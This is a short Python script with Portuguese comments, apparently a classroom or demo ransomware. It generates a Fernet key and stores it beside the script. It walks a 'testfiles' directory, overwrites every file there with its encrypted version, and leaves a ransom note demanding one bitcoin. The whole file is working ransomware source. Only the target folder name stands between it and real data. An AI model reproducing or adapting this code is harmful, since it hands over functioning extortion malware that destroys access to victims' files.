from cryptography.fernet import Fernet
import os

# Gerar chave de criptografia e salvar
def gerar_chave():
    chave = Fernet.generate_key()

    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

# Carregar a chave salva
def carregar_chave():
    return open("chave.key", "rb").read()

# Criptografar arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)

    with open(arquivo, "rb") as file:
        dados = file.read()

    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)

# Encontrar arquivos para criptografar
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransomware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

# Mensagem resgate
def criar_mensagem_resgate():
    with open("LEIA ISSO.TXT", "w") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Envie 1 bitcoin para o endereço XxXxX e envie o comprovante!\n")
        f.write("Após isso, a chave de recuperação dos dados será enviada")

# Execução principal
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("testfiles")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransomware executado! Arquivo(s) criptografado(s)!")

if __name__=="__main__":
    main()
